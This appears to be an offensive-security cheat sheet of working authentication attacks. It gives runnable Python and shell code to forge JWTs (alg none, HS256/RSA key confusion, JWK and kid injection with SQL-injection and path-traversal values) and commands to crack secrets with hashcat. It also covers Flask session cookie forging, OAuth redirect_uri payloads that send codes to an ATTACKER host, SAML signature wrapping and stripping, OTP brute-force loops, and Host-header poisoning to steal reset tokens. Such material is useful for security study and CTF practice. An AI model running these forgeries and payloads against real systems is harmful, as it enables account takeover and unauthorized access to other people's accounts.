# Auth

## JWT

```bash
jwt_tool TOKEN
jwt_tool TOKEN -C -d /usr/share/wordlists/rockyou.txt
```

Tool: https://github.com/ticarpi/jwt_tool

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
python3 jwt_tool.py TOKEN
python3 jwt_tool.py TOKEN -C -d /usr/share/wordlists/rockyou.txt
python3 jwt_tool.py TOKEN -T
```

Decode by hand:

```bash
python - 'TOKEN' <<'PY'
import base64, json, sys
t = sys.argv[1] if len(sys.argv) > 1 else "TOKEN"
for part in t.split(".")[:2]:
    part += "=" * (-len(part) % 4)
    print(json.dumps(json.loads(base64.urlsafe_b64decode(part)), indent=2))
PY
```

```python
import jwt

print(jwt.encode({"sub": "admin"}, "JWT_SECRET", algorithm="HS256"))
```

## Default Secrets

```text
secret
your-secret-key
changeme
password
admin
dev
test
```

## alg none

```python
import base64
import json

def b64(x):
    return base64.urlsafe_b64encode(json.dumps(x).encode()).rstrip(b"=").decode()

print(b64({"alg": "none", "typ": "JWT"}) + "." + b64({"sub": "admin"}) + ".")
```

## HS256 With RSA Public Key

Use when verifier accepts both `RS256` and `HS256` and passes the RSA public key as the verify key.

```python
import base64
import hashlib
import hmac
import json

pub = open("public.pem", "rb").read()

def b64(x):
    if isinstance(x, dict):
        x = json.dumps(x, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(x).rstrip(b"=").decode()

header = {"alg": "HS256", "typ": "JWT"}
payload = {"sub": "admin", "username": "admin", "role": "admin"}
msg = (b64(header) + "." + b64(payload)).encode()
sig = hmac.new(pub, msg, hashlib.sha256).digest()
print(msg.decode() + "." + b64(sig))
```

## JWK Header

Use when verifier trusts `jwk` from the token header.

```bash
openssl genrsa -out key.pem 2048
openssl rsa -in key.pem -pubout -out pub.pem
```

```python
import base64
import jwt
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

key = serialization.load_pem_private_key(open("key.pem", "rb").read(), password=None)
pub = key.public_key().public_numbers()

def b64int(n):
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

jwk = {"kty": "RSA", "n": b64int(pub.n), "e": b64int(pub.e)}
headers = {"alg": "RS256", "jwk": jwk}
print(jwt.encode({"sub": "admin", "role": "admin"}, key, algorithm="RS256", headers=headers))
```

## jku / x5u / kid

```json
{"alg":"RS256","jku":"https://ATTACKER/jwks.json","kid":"pwn"}
{"alg":"RS256","x5u":"https://ATTACKER/cert.pem","kid":"pwn"}
{"alg":"HS256","kid":"../../../../tmp/key"}
{"alg":"HS256","kid":"1' UNION SELECT 'secret'-- -"}
```

Minimal JWKS:

```json
{"keys":[{"kty":"RSA","kid":"pwn","use":"sig","alg":"RS256","n":"BASE64URL_N","e":"AQAB"}]}
```

### kid File Path And SQLi

If `kid` is used as a filename to load the HMAC key, point it at an empty/known file and sign with that content:

```python
import base64
import hashlib
import hmac
import json

def b64(x):
    if isinstance(x, dict):
        x = json.dumps(x, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(x).rstrip(b"=").decode()

header = {"alg": "HS256", "typ": "JWT", "kid": "../../../../../../dev/null"}
payload = {"sub": "admin", "role": "admin"}
msg = (b64(header) + "." + b64(payload)).encode()
sig = hmac.new(b"", msg, hashlib.sha256).digest()
print(msg.decode() + "." + b64(sig))
```

Other `kid` shapes to try:

```json
{"alg":"HS256","kid":"/dev/null"}
{"alg":"HS256","kid":"../../../../../../etc/passwd"}
{"alg":"HS256","kid":"1' UNION SELECT 'secret'-- -"}
{"alg":"HS256","kid":"../../../../tmp/key"}
```

If `kid` is concatenated into SQL, aim for a known key value or an error-based leak. If `kid` is path traversal, try known files with predictable contents.

### JWT Cracking And Claim Checks

```bash
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
jwt_tool TOKEN -C -d /usr/share/wordlists/rockyou.txt
jwt_tool TOKEN -T
```

`-m 16500` is Hashcat's JWT HS256 mode. Save the full compact token in `jwt.txt`.

Claims worth testing:

```text
alg       try none/None/NONE, HS256 with public key, jku/x5u/jwk injection
kid       path traversal, SQLi, command injection, key confusion
exp/nbf   expired token, far-future nbf/iat, missing exp
iss/aud   wrong issuer/audience accepted, absent validation
sub/role  change subject/role/admin/email after signature bypass
nonce     reuse or omit nonce in OIDC ID token
```

Also test duplicate JSON keys, trailing dots, empty signature, and token replay after logout/password change.

## Flask Cookie

Use when source leaks `SECRET_KEY`.

Tool: https://github.com/paradoxis/flask-unsign

```bash
python3 -m pip install flask-unsign[wordlist]
flask-unsign --decode --cookie 'COOKIE'
flask-unsign --unsign --cookie 'COOKIE' --wordlist /usr/share/wordlists/rockyou.txt
flask-unsign --sign --secret 'SECRET_KEY' --cookie "{'user':'admin'}"
```

## Parser Bypass

```http
GET /login?role=user&role=admin
Content-Type: application/x-www-form-urlencoded

username=admin&username=user&password=x
```

```json
{"username":"admin ","password":"x"}
{"username":"admin\u00a0","password":"x"}
{"username":["guest","admin"],"password":"x"}
```

## Headers

```http
X-Forwarded-User: admin
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-Host: localhost
```

## NULL / Zero-Value Role

A database `NULL` can become the zero value of an integer in the application language. In Go, `Scan` into a plain `int` returns `converting NULL to int is unsupported`; if the handler only checks `sql.ErrNoRows` and ignores that error, the destination remains zero. If the admin role is also zero, the missing value becomes admin.

```sql
CREATE TABLE users (
  id SERIAL PRIMARY KEY,
  username TEXT UNIQUE NOT NULL,
  password_hash TEXT NOT NULL,
  permission_level INT   -- no DEFAULT, NULL on insert
);
```

```go
const (
    PermissionAdmin = 0
    PermissionUser  = 1
)

var perms int
// NULL -> Scan error; if ignored, perms stays 0
row.Scan(&id, &hash, &perms)
```

Look for non-atomic registration:

```text
INSERT user (permission_level = NULL)
        <-- race window: login here
UPDATE user SET permission_level = 1
```

Fire registration and many logins concurrently. A login during the window can receive an admin JWT. See [API / Logic](api-logic.md) for a race harness.

## Client-Side Authorization

Never trust a role or domain check that only exists in the browser:

```javascript
if (!email.endsWith("@company.example")) {
  return showError("employees only");
}
```

The API may accept any email, any role field, or an auto-verified account. Replay the request directly:

```bash
curl -s -X POST https://HOST/api/auth/register \
  -H 'Content-Type: application/json' \
  -d '{"email":"attacker@example.net","password":"Password123!"}'
```

See [Recon / OSINT](recon.md) for the full discovery chain.

## OAuth / OIDC

Inspect the discovery document and flow endpoints first:

```text
/.well-known/openid-configuration
/.well-known/oauth-authorization-server
/oauth/authorize
/oauth/token
/oauth/callback
/userinfo
/jwks.json
```

Authorization request examples:

```text
/oauth/authorize?response_type=code&client_id=CLIENT&redirect_uri=https://HOST/callback&scope=openid+profile&state=RANDOM
/oauth/authorize?response_type=token&client_id=CLIENT&redirect_uri=https://ATTACKER/callback&scope=openid+profile
/oauth/authorize?response_type=code&client_id=CLIENT&redirect_uri=https://HOST/callback&scope=openid+profile+admin&state=x
```

### redirect_uri Validation

Exact-match validation is required; look for weak prefix/suffix/path checks:

```text
redirect_uri=https://HOST/callback
redirect_uri=https://HOST/callback/../ATTACKER
redirect_uri=https://HOST/callback%2f..%2f..%2fATTACKER
redirect_uri=https://HOST/callback?next=https://ATTACKER
redirect_uri=https://HOST/callback#https://ATTACKER
redirect_uri=https://HOST.ATTACKER/callback
redirect_uri=https://ATTACKER.HOST/callback
redirect_uri=https://HOST@ATTACKER/callback
redirect_uri=https://HOST%2f@ATTACKER/callback
redirect_uri=https://HOST/callback@ATTACKER
redirect_uri=https://HOST:443/callback
redirect_uri=http://HOST/callback
redirect_uri=https://sub.HOST/callback
redirect_uri=https://localhost/callback
```

Test:

- Wildcard or subdomain trust (`*.HOST`).
- Path traversal / encoded slash differences between validator and router.
- Open redirect on an allowed callback path, chaining to attacker.
- `redirect_uri` omitted, duplicated, or supplied in both query and body.
- Loopback redirect (`http://localhost`) allowed for public clients; can leak codes to localhost services.

### State, PKCE, And Code Handling

```text
state omitted / static / predictable
state not tied to the browser session
code reused more than once
code accepted for a different client_id or redirect_uri
PKCE missing or plain; code_verifier not checked
code returned in Referer to third-party resources
response_mode=fragment / form_post / query
```

- Missing `state` can enable login CSRF/account linking: start a flow as attacker, make victim complete it, or replay a callback.
- If the authorization code leaks through Referer/logs, redeem it at `/oauth/token` before it expires.
- Test whether the token endpoint accepts `grant_type=client_credentials`, `password`, or refresh tokens with a public client.

### ID Token And Account Linking

Decode ID tokens like JWTs and check:

```text
signature verified against trusted JWKS only
alg allowlist (reject none/HS256 confusion)
iss, aud, exp, iat, nonce validated
email_verified checked before linking by email
sub is stable and used as account key
email mutable / case-insensitive duplicate accounts
```

Account takeover patterns:

- Register a local account with the victim's email before the victim logs in with OAuth; provider asserts email but `email_verified` is false or ignored.
- Link accounts by matching `email` only; change the email in one provider account to claim another user.
- Trust user-controlled `picture`, `name`, `preferred_username`, or `upn` for admin decisions.
- Change `sub`/`email` in a self-signed token if signature validation is weak or skipped.

## SAML

SAML responses usually arrive as base64 `SAMLResponse`, often in a POST form to `/saml/acs` or `/sso/saml`. Decode and inspect the XML:

```bash
echo 'BASE64_SAML_RESPONSE' | base64 -d | xmllint --format -
```

Common checks:

```text
signature missing or not required
signature covers the Response but not the Assertion
signature covers the Assertion but the app reads a second unsigned Assertion
XML signature wrapping (XSW)
NameID / attribute tampering (admin, role, email)
comment injection in NameID
XXE in the SAML XML (see XXE page)
RelayState open redirect
IdP-initiated unsolicited response accepted
replay / no InResponseTo / no Destination / no NotOnOrAfter validation
```

### XML Signature Wrapping

XSW moves the validly signed assertion into another location while inserting a malicious assertion that the application consumes. Typical mutations:

- Duplicate `<Assertion>` elements; one signed original, one edited copy.
- Copy the signed assertion into `<Extensions>` or an unused `Response` element while the application reads the forged sibling.
- Change `ID`/`IDRef` values, add comments inside IDs, or use duplicate IDs.
- Move the `<ds:Signature>` to cover the wrapper instead of the assertion.

Use Burp Suite with a SAML extension (for example SAML Raider) to decode, inspect signatures, and test XSW variants.

### Signature Stripping And Claim Tampering

If the application does not enforce signature validation, remove `<ds:Signature>` or replace the assertion with an unsigned one and set:

```xml
<saml:NameID>admin</saml:NameID>
<saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>
```

Also test:

- Self-signed certificate in `<KeyInfo>` trusted by the app.
- `SignatureMethod` / digest algorithm confusion.
- `Destination` or `Recipient` not checked against the current host.
- `RelayState` reflected into redirects without validation.
- Replaying a valid response from another session or after logout.
- XXE/SSRF via external entities in the SAML XML.

OAuth and SAML parsing bugs are often parser differentials: the component that verifies the assertion and the component that reads the identity see different XML nodes.

## 2FA / OTP Bypass

Check each step independently:

```http
POST /verify HTTP/1.1
Host: HOST
Content-Type: application/json

{"otp":"000000"}
```

Try:

```text
no otp field
otp="" / null / [] / ["000000"]
wrong otp response with status 200 only {success:false}
change response body/status via Burp Match & Replace
step skip: go straight to /dashboard after login
otp reused after success
otp from another session / another user
backup code reuse / missing rate limit
race condition: many parallel verifies for one code
brute force 4-6 digit codes
```

Example parallel verification loop (authorized CTF targets only):

```bash
for i in $(seq 1 200); do
  curl -s -X POST http://HOST/verify \
    -H 'Content-Type: application/json' \
    -H 'Cookie: session=SESSION' \
    -d '{"otp":"123456"}' &
done
wait
```

Test whether the OTP is bound to the session/user, whether the success response is enforced server-side, and whether rate limiting can be bypassed with headers, IP rotation, or parameter variation.

## Password Reset And Session Checks

Password reset flow checks:

```text
token entropy / predictability
token reused or still valid after password change
token not bound to user/email
change email/user_id in the reset request
token leaked in Referer, logs, or cache
reset link Host header poisoning
account enumeration via response/time differences
```

Host header poisoning test:

```http
POST /forgot-password HTTP/1.1
Host: ATTACKER
X-Forwarded-Host: ATTACKER
Content-Type: application/x-www-form-urlencoded

email=victim@example.com
```

Inspect the reset link received by the victim; if it points to `ATTACKER`, capture the token.

Session checks:

```text
session cookie flags: HttpOnly, Secure, SameSite, Path, Domain
session fixation: set known session ID before login, see if accepted
logout does not invalidate server-side session
role change after login not reflected/checked
remember-me token predictable or not rotated
```
